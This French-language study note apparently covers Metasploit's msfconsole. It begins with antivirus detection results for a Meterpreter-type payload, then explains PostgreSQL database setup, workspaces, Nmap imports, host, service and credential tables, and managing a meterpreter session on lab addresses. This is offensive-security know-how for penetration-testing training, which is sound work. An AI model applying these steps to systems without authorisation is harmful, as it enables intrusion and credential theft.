 Kaspersky             true      21.0.1.45                                                       HEUR:Trojan.Win32.Generic                                  20220505
 Kingsoft              false     2017.9.26.565                                                                                                              20220505
 Lionic                false     7.5                                                                                                                        20220505
 MAX                   true      2019.9.16.1                                                     malware (ai score=89)                                      20220505
 Malwarebytes          true      4.2.2.27                                                        Trojan.Rozena                                              20220505
 MaxSecure             true      1.0.0.1                                                         Trojan.Malware.300983.susgen                               20220505
 McAfee                true      6.0.6.653                                                       Swrort.i                                                   20220505
 McAfee-GW-Edition     true      v2019.1.2+3728                                                  BehavesLike.Win32.Swrort.lh                                20220505
 MicroWorld-eScan      true      14.0.409.0                                                      Trojan.CryptZ.Gen                                          20220505
 Microsoft             true      1.1.19200.5                                                     Trojan:Win32/Meterpreter.A                                 20220505
 NANO-Antivirus        true      1.0.146.25588                                                   Virus.Win32.Gen-Crypt.ccnc                                 20220505
 Paloalto              false     0.9.0.1003                                                                                                                 20220505
 Panda                 false     4.6.4.2                                                                                                                    20220504
 Rising                true      25.0.0.27                                                       Trojan.Generic@AI.100 (RDMK:cmRtazqDtX58xtB5RYP2bMLR5Bv1)  20220505
 SUPERAntiSpyware      true      5.6.0.1032                                                      Trojan.Backdoor-Shell                                      20220430
 Sangfor               true      2.14.0.0                                                        Trojan.Win32.Save.a                                        20220415
 SentinelOne           true      22.2.1.2                                                        Static AI - Malicious PE                                   20220330
 Sophos                true      1.4.1.0                                                         ML/PE-A + Mal/EncPk-ACE                                    20220505
 Symantec              true      1.17.0.0                                                        Packed.Generic.347                                         20220505
 TACHYON               false     2022-05-05.02                                                                                                              20220505
 Tencent               true      1.0.0.1                                                         Trojan.Win32.Cryptz.za                                     20220505
 TrendMicro            true      11.0.0.1006                                                     BKDR_SWRORT.SM                                             20220505
 TrendMicro-HouseCall  true      10.0.0.1040                                                     BKDR_SWRORT.SM                                             20220505
 VBA32                 false     5.0.0                                                                                                                      20220505
 ViRobot               true      2014.3.20.0                                                     Trojan.Win32.Elzob.Gen                                     20220504
 VirIT                 false     9.5.188                                                                                                                    20220504
 Webroot               false     1.0.0.403                                                                                                                  20220505
 Yandex                true      5.5.2.24                                                        Trojan.Rosena.Gen.1                                        20220428
 Zillya                false     2.0.0.4625                                                                                                                 20220505
 ZoneAlarm             true      1.0                                                             HEUR:Trojan.Win32.Generic                                  20220505
 Zoner                 false     2.2.2.0                                                                                                                    20220504
 tehtris               false     v0.1.2                                                                                                                     20220505
```

## Databases:

{% hint style="info" %}
`Databases`sont `msfconsole`utilisés pour suivre vos résultats. Il n'est pas surprenant que lors d'évaluations de machines encore plus complexes, et encore moins de réseaux entiers, les choses peuvent devenir un peu floues et compliquées en raison de la quantité considérable de résultats de recherche, de points d'entrée, de problèmes détectés, d'informations d'identification découvertes, etc. C'est ici que les bases de données entrent en jeu. `Msfconsole`prend en charge de manière intégrée le système de base de données PostgreSQL. Grâce à lui, nous disposons d'un accès direct, rapide et facile aux résultats d'analyse avec la possibilité supplémentaire d'importer et d'exporter les résultats en conjonction avec des outils tiers. Les entrées de base de données peuvent également être utilisées pour configurer directement les paramètres du module Exploit avec les résultats déjà existants.
{% endhint %}

### Setting up the Database

Tout d'abord, nous devons nous assurer que le serveur PostgreSQL est opérationnel sur notre machine hôte. Pour ce faire, saisissez la commande suivante :

**Statut de PostgreSQL**

```bash
sudo service postgresql status
```

**Démarrer PostgreSQL**

```bash
sudo systemctl start postgresql
```

**Lancer une base de données**

```bash
sudo msfdb init
```

**Connexion à la base de données initiée**

```bash
sudo msfdb run
```

{% hint style="warning" %}
Si, toutefois, nous avons déjà configuré la base de données et que nous ne sommes pas en mesure de modifier le mot de passe en nom d'utilisateur MSF, procédez avec ces commandes :
{% endhint %}

**Réinitialisation de la base de données**

```bash
msfdb reinit
cp /usr/share/metasploit-framework/config/database.yml ~/.msf4/
sudo service postgresql restart
msfconsole -q
```

### Using the Database

```bash
help database

Database Backend Commands
=========================

    Command           Description
    -------           -----------
    db_connect        Connect to an existing database
    db_disconnect     Disconnect from the current database instance
    db_export         Export a file containing the contents of the database
    db_import         Import a scan result file (filetype will be auto-detected)
    db_nmap           Executes nmap and records the output automatically
    db_rebuild_cache  Rebuilds the database-stored module cache
    db_status         Show the current database status
    hosts             List all hosts in the database
    loot              List all loot in the database
    notes             List all notes in the database
    services          List all services in the database
    vulns             List all vulnerabilities in the database
    workspace         Switch between database workspaces
```

Après avoir confirmé que la base de données est correctement connectée, nous pouvons organiser notre `Workspaces`

#### Workspaces:

Nous pouvons penser de `Workspaces`la même manière que nous penserions aux dossiers d'un projet. Nous pouvons séparer les différents résultats d'analyse, les hôtes et les informations extraites par IP, sous-réseau, réseau ou domaine.

```bash
workspace -a Target_1

[*] Added workspace: Target_1
[*] Workspace: Target_1


msf6 > workspace Target_1

[*] Workspace: Target_1


msf6 > workspace

  default
* Target_1
```

### Importing Scan Results

Ensuite, supposons que nous souhaitons importer un fichier `Nmap scan`d'un hôte dans l'espace de travail de notre base de données pour mieux comprendre la cible

```bash
msf6 > db_import Target.xml

[*] Importing 'Nmap XML' data
[*] Import: Parsing with 'Nokogiri v1.10.9'
[*] Importing host 10.10.10.40
[*] Successfully imported ~/Target.xml


msf6 > hosts

Hosts
=====

address      mac  name  os_name  os_flavor  os_sp  purpose  info  comments
-------      ---  ----  -------  ---------  -----  -------  ----  --------
10.10.10.40             Unknown                    device


msf6 > services

Services
========

host         port   proto  name          state  info
----         ----   -----  ----          -----  ----
10.10.10.40  135    tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  139    tcp    netbios-ssn   open   Microsoft Windows netbios-ssn
10.10.10.40  445    tcp    microsoft-ds  open   Microsoft Windows 7 - 10 microsoft-ds workgroup: WORKGROUP
10.10.10.40  49152  tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  49153  tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  49154  tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  49155  tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  49156  tcp    msrpc         open   Microsoft Windows RPC
10.10.10.40  49157  tcp    msrpc         open   Microsoft Windows RPC
```

### Using Nmap Inside MSFconsole

Alternativement, nous pouvons utiliser Nmap directement depuis msfconsole ! Pour scanner directement depuis la console sans avoir à passer en arrière-plan ou à quitter le processus, utilisez la `db_nmap`commande.

```bash
db_nmap -sV -sS 10.10.10.8

[*] Nmap: Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-17 21:04 UTC
[*] Nmap: Nmap scan report for 10.10.10.8
[*] Nmap: Host is up (0.016s latency).
[*] Nmap: Not shown: 999 filtered ports
[*] Nmap: PORT   STATE SERVICE VERSION
[*] Nmap: 80/TCP open  http    HttpFileServer httpd 2.3
[*] Nmap: Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

### Data Backup

Une fois la session terminée, assurez-vous de sauvegarder vos données si quelque chose se produit avec le service PostgreSQL. Pour ce faire, utilisez la `db_export`commande.

```bash
db_export -h

Usage:
    db_export -f <format> [filename]
    Format can be one of: xml, pwdump
```

#### Hôtes:

Les hôtes peuvent également être ajoutés manuellement sous forme d'entrées distinctes dans ce tableau. Après avoir ajouté nos hôtes personnalisés, nous pouvons également organiser le format et la structure du tableau, ajouter des commentaires, modifier les informations existantes, etc.

```bash
hosts -h

Usage: hosts [ options ] [addr1 addr2 ...]

OPTIONS:
  -a,--add          Add the hosts instead of searching
  -d,--delete       Delete the hosts instead of searching
  -c <col1,col2>    Only show the given columns (see list below)
  -C <col1,col2>    Only show the given columns until the next restart (see list below)
  -h,--help         Show this help information
  -u,--up           Only show hosts which are up
  -o <file>         Send output to a file in CSV format
  -O <column>       Order rows by specified column number
  -R,--rhosts       Set RHOSTS from the results of the search
  -S,--search       Search string to filter by
  -i,--info         Change the info of a host
  -n,--name         Change the name of a host
  -m,--comment      Change the comment of a host
  -t,--tag          Add or specify a tag to a range of hosts
```

#### Services La `services`commande fonctionne de la même manière que la précédente. Elle contient un tableau avec des descriptions et des informations sur les services découverts lors des analyses ou des interactions. De la même manière que la commande ci-dessus, les entrées ici sont hautement personnalisables.

```bash
services -h

Usage: services [-h] [-u] [-a] [-r <proto>] [-p <port1,port2>] [-s <name1,name2>] [-o <filename>] [addr1 addr2 ...]

  -a,--add          Add the services instead of searching
  -d,--delete       Delete the services instead of searching
  -c <col1,col2>    Only show the given columns
  -h,--help         Show this help information
  -s <name>         Name of the service to add
  -p <port>         Search for a list of ports
  -r <protocol>     Protocol type of the service being added [tcp|udp]
  -u,--up           Only show services which are up
  -o <file>         Send output to a file in csv format
  -O <column>       Order rows by specified column number
  -R,--rhosts       Set RHOSTS from the results of the search
  -S,--search       Search string to filter by
  -U,--update       Update data for existing service
```

#### Informations d'identification

La `creds`commande permet de visualiser les informations d'identification collectées lors de vos interactions avec l'hôte cible. Nous pouvons également ajouter des informations d'identification manuellement, faire correspondre les informations d'identification existantes avec les spécifications du port, ajouter des descriptions, etc.

## Sessions:

### Sessions

> MSFconsole peut gérer plusieurs modules en même temps. C'est l'une des nombreuses raisons pour lesquelles elle offre à l'utilisateur une telle flexibilité. Cela se fait grâce à l'utilisation de `Sessions`, qui crée des interfaces de contrôle dédiées pour tous vos modules déployés.
>
> Une fois plusieurs sessions créées, nous pouvons basculer entre elles et lier un module différent à l'une des sessions en arrière-plan pour l'exécuter ou les transformer en tâches. Notez qu'une fois qu'une session est placée en arrière-plan, elle continuera à s'exécuter et notre connexion à l'hôte cible persistera. Les sessions peuvent cependant mourir si quelque chose se passe mal pendant l'exécution de la charge utile, ce qui entraîne la rupture du canal de communication.

**Listing Active Sessions**

Nous pouvons utiliser la `sessions`commande pour afficher nos sessions actuellement actives.

```bash
msf6 exploit(windows/smb/psexec_psh) > sessions

Active sessions
===============

  Id  Name  Type                     Information                 Connection
  --  ----  ----                     -----------                 ----------
  1         meterpreter x86/windows  NT AUTHORITY/SYSTEM @ MS01  10.10.10.129:443 -> 10.10.10.205:50501 (10.10.10.205)
```

**Interacting with a Session**

Vous pouvez utiliser la `sessions -i [no.]`commande pour ouvrir une session spécifique.

```shell-session
msf6 exploit(windows/smb/psexec_psh) > sessions -i 1
[*] Starting interaction with 1...

meterpreter >
```

### Toutes les notes

<table><thead><tr><th data-type="content-ref"></th></tr></thead><tbody><tr><td><a href="metasploit-enumeration-services.md">metasploit-enumeration-services.md</a></td></tr></tbody></table>
